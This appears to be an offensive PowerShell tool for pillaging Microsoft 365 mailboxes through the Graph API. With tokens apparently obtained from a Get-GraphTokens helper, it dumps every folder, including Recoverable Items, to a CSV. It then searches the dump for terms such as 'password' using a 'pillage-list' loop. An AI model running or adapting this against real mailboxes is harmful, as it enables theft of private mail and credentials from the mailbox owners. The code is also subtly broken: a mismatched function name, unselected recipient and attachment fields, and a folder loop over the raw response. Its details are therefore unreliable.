function Get-GraphErrorHint {
    param([int]$StatusCode)
    switch ($StatusCode) {
        400 { "bad request — record data possibly malformed" }
        401 { "token invalid or expired — re-authenticate" }
        403 { "access denied — insufficient mailbox rights" }
        404 { "not found — folder/mailbox does not exist" }
        429 { "throttled — retry in a few seconds" }
        500 { "server-side error" }
        503 { "service unavailable — throttled or offline" }
        default { "HTTP $StatusCode" }
    }
}

function Get-MailboxText {
    # Fetch a mailbox's messages (PLAIN TEXT bodies) from ALL folders —
    # top-level AND nested child folders — export to CSV for Search-CsvMail.
    # Tokens: pass -Tokens $tokens (populated via Get-GraphTokens, e.g. with
    # -Client Custom -ClientID 707fc315-4705-4e0b-8c00-37e0a0cad254 for Mail.Read.Shared)
    # or rely on the session $tokens variable.
    param(
        [Parameter(Mandatory)]
        [string]$Mailbox,
        [object[]]$Tokens,
        [string]$OutFile = ".\emails-text.csv",
        [int]$Top = 200
    )

    # accept -Tokens like Get-Inbox does, fall back to the session $tokens variable
    if (-not $Tokens -and $tokens) { $Tokens = $tokens }
    if (-not $Tokens) { Write-Error "No tokens supplied — pass -Tokens `$tokens or authenticate first."; return }
    $access_token = $Tokens.access_token

    $script:rows = @()
    $headers = @{
        Authorization = "Bearer $access_token"
        Prefer        = 'outlook.body-content-type="Text"'
    }

    # dump one folder's messages, then recurse into its childFolders
    function Dump-Folder {
        param([string]$FolderId, [string]$FolderName)
        Write-Host "  [dump] $FolderName"
        $uri = "https://graph.microsoft.com/v1.0/users/$Mailbox/mailFolders/$FolderId/messages?`$top=$Top&`$select=subject,sender,receivedDateTime,bodyPreview,body"
        try {
            $request = Invoke-RestMethod -Method Get -Uri $uri -Headers $headers
        } catch {
            $code = if ($_.Exception.Message -match 'success: (\d+)') { [int]$Matches[1] } else { 0 }
            Write-Host "  [fail] Could not read folder '$FolderName' (id $FolderId): $(Get-GraphErrorHint $code)"
            return
        }
        foreach ($m in $request.value) {
            $script:rows += [PSCustomObject]@{
                Folder    = $FolderName
                Subject   = $m.subject
                Sender    = $m.sender.emailAddress.address
                Receivers = ($m.toRecipients.emailAddress.address -join '; ')
                Date      = $m.receivedDateTime
                Body      = $m.body.content
                BodyPreview  = $m.bodyPreview
                HasAttachments = $m.hasAttachments
            }
        }
        $next = $request.'@odata.nextLink'
        while ($next) {
            $request = Invoke-RestMethod -Method Get -Uri $next -Headers $headers
            foreach ($m in $request.value) {
                $script:rows += [PSCustomObject]@{
                    Folder    = $FolderName
                    Subject   = $m.subject
                    Sender    = $m.sender.emailAddress.address
                    Receivers = ($m.toRecipients.emailAddress.address -join '; ')
                    Date      = $m.receivedDateTime
                    Body      = $m.body.content
                BodyPreview  = $m.bodyPreview
                HasAttachments = $m.hasAttachments
                }
            }
            $next = $request.'@odata.nextLink'
        }
        # recurse into nested folders
        try {
            $kids = Invoke-RestMethod -Method Get -Uri "https://graph.microsoft.com/v1.0/users/$Mailbox/mailFolders/$FolderId/childFolders" -Headers $headers
            foreach ($kid in $kids.value) {
                Dump-Folder -FolderId $kid.id -FolderName "$FolderName/$($kid.displayName)"
            }
        } catch { }
    }

    # discover top-level folders (falls back to well-known folder list if discovery fails)
    $topFolders = @()
    try {
        $topFolders = Invoke-RestMethod -Method Get -Uri "https://graph.microsoft.com/v1.0/users/$Mailbox/mailFolders" -Headers $headers
        Write-Host "Discovered $($topFolders.Count) top-level folders in $Mailbox"
    } catch {
        $code = if ($_.Exception.Message -match 'success: (\d+)') { [int]$Matches[1] } else { 0 }
        Write-Warning "Could not enumerate folders for '$Mailbox': $(Get-GraphErrorHint $code) — using well-known folder list"
        $topFolders = @(
            [PSCustomObject]@{ id = "inbox"; displayName = "Inbox" },
            [PSCustomObject]@{ id = "sentitems"; displayName = "Sent Items" },
            [PSCustomObject]@{ id = "deleteditems"; displayName = "Deleted Items" },
            [PSCustomObject]@{ id = "drafts"; displayName = "Drafts" },
            [PSCustomObject]@{ id = "archive"; displayName = "Archive" },
            [PSCustomObject]@{ id = "junkemail"; displayName = "Junk Email" },
            [PSCustomObject]@{ id = "outbox"; displayName = "Outbox" },
            [PSCustomObject]@{ id = "conversationhistory"; displayName = "Conversation History" },
            [PSCustomObject]@{ id = "voicemail"; displayName = "Voice Mail" },
            [PSCustomObject]@{ id = "scheduled"; displayName = "Scheduled" },
            [PSCustomObject]@{ id = "clutter"; displayName = "Clutter" },
            [PSCustomObject]@{ id = "conflicts"; displayName = "Conflicts" },
            [PSCustomObject]@{ id = "msgfolderroot"; displayName = "Top of Information Store" },
            [PSCustomObject]@{ id = "recoverableitemsdeletions"; displayName = "Recoverable Items - Deletions" },
            [PSCustomObject]@{ id = "recoverableitemsversions"; displayName = "Recoverable Items - Versions" },
            [PSCustomObject]@{ id = "recoverableitemspurges"; displayName = "Recoverable Items - Purges" },
            [PSCustomObject]@{ id = "recoverableitemsroot"; displayName = "Recoverable Items - Root" }
        )
    }

    foreach ($folder in $topFolders) {
        if ($folder.PSObject.Properties['totalItemCount'] -and $folder.totalItemCount -eq 0 -and -not $folder.childFolderCount) {
            Write-Host "  [skip] $($folder.displayName) (empty)"
            continue
        }
        Dump-Folder -FolderId $folder.id -FolderName $folder.displayName
    }

    $script:rows | Export-Csv $OutFile -NoTypeInformation
    Write-Host "Exported $($script:rows.Count) plain-text messages from all folders to $OutFile"
}

# usage:
#   . .\Get-MailboxText.ps1
#   Get-MailboxText -Mailbox <mailbox> -OutFile .\emails-text.csv
#   Search-CsvMail -Path .\emails-text.csv -Word "password"

function Search-CsvMailbox {
    # Search the CSV produced by Get-MailboxText for a term across Subject and
    # Body — reports EVERY instance with context, highlighted.
    # Loop example (pillage-list.txt = one search term per line):
    #   Get-Content ./pillage-list.txt | ForEach-Object {
    #       Write-Host "[*] $_"
    #       Search-CsvMailbox -Path .\emails-text.csv -Word $_ -OutFile ".\hits-$_.csv"
    #   }
    param(
        [Parameter(Mandatory)]
        [string]$Path,

        [Parameter(Mandatory)]
        [string]$Word,

        [int]$Context = 20,

        [string]$OutFile = ""
    )

    if ([string]::IsNullOrWhiteSpace($Word)) { Write-Error "Search word required"; return }

    $esc = [char]27
    $resolvedPath = $ExecutionContext.SessionState.Path.GetUnresolvedProviderPathFromPSPath($Path)
    $pattern = [regex]::Escape($Word)
    $highlight = { param($m) "$esc[31;1m$($m.Value)$esc[0m" }

    $rows = Import-Csv -Path $resolvedPath | ForEach-Object {
        $row = $_
        foreach ($field in 'Subject', 'Body') {
            if (-not $row.$field) { continue }
            (($row.$field) -split '\r?\n') | ForEach-Object {
                $line = $_.Trim()
                $pos = 0

                while ($true) {
                    $idx = $line.IndexOf($Word, $pos, [System.StringComparison]::OrdinalIgnoreCase)
                    if ($idx -lt 0) { break }

                    $start = [Math]::Max(0, $idx - $Context)
                    $end = [Math]::Min($line.Length, $idx + $Word.Length + $Context)
                    $snippet = $line.Substring($start, $end - $start)

                    [PSCustomObject]@{
                        Word    = $Word
                        Subject = $row.Subject
                        Folder  = $row.Folder
                        Date    = $row.Date
                        Field   = $field
                        Line    = [regex]::Replace($snippet, $pattern, $highlight, 'IgnoreCase')
                    }

                    $pos = $idx + $Word.Length
                }
            }
        }
    }

    $count = @($rows).Count
    if ($OutFile) {
        $rows | Export-Csv $OutFile -NoTypeInformation
        Write-Host "[*] $count match(es) for '$Word' written to $OutFile"
    }
    elseif ($count) {
        $rows | Format-Table -AutoSize -Wrap
        Write-Host "[*] $count match(es) for '$Word'"
    }
    else {
        Write-Host "[*] No matches for '$Word'"
    }
}
